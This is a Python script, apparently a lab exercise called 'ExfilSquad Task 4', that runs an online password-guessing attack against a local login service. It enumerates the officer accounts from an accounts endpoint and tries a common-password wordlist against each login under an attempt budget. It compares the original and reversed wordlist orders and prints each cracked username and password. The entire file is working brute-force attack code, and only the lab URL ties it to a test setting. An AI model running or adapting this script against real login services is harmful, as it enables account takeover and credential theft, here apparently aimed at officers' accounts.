import time
import requests

LAB_URL = "http://127.0.0.1:8000"

ORIGINAL_LIST = [
    "password", "123456", "sunshine", "admin123", "P@ssw0rd",
    "police", "warrant", "welcome", "letmein", "qwerty", "dragon", "shadow"
]
REVERSED_LIST = list(reversed(ORIGINAL_LIST))


def run_order_test(label: str, wordlist: list[str], budget: int):
    r_acc = requests.get(f"{LAB_URL}/lab/accounts", timeout=2)
    if r_acc.status_code != 200:
        r_acc = requests.get(f"{LAB_URL}/api/officers", timeout=2)
    officers = r_acc.json()["accounts"]

    attempts = 0
    cracked = []
    t0 = time.monotonic()

    for user in officers:
        for pw in wordlist:
            if attempts >= budget:
                break
            res = requests.post(
                f"{LAB_URL}/login", json={"username": user, "password": pw}, timeout=2)
            if res.status_code == 404:
                res = requests.post(
                    f"{LAB_URL}/api/login", json={"username": user, "password": pw}, timeout=2)
            attempts += 1
            if res.json().get("authenticated") is True:
                cracked.append(f"{user}={pw}")
                break
        if attempts >= budget:
            break

    dt = time.monotonic() - t0
    print(f"{label:16} | Budget={budget:3d} | Attempts={attempts:3d} | Cracked={len(cracked)}/8 | Time={dt:.3f}s | Hits: {', '.join(cracked) or 'None'}")


print("\n=== ExfilSquad Task 4: Wordlist Ordering & Attempt-Budget Experiment ===")
print("-" * 105)
for cap in (25, 45, 100):
    run_order_test("Original Order", ORIGINAL_LIST, cap)
    run_order_test("Reversed Order", REVERSED_LIST, cap)
    print("-" * 105)
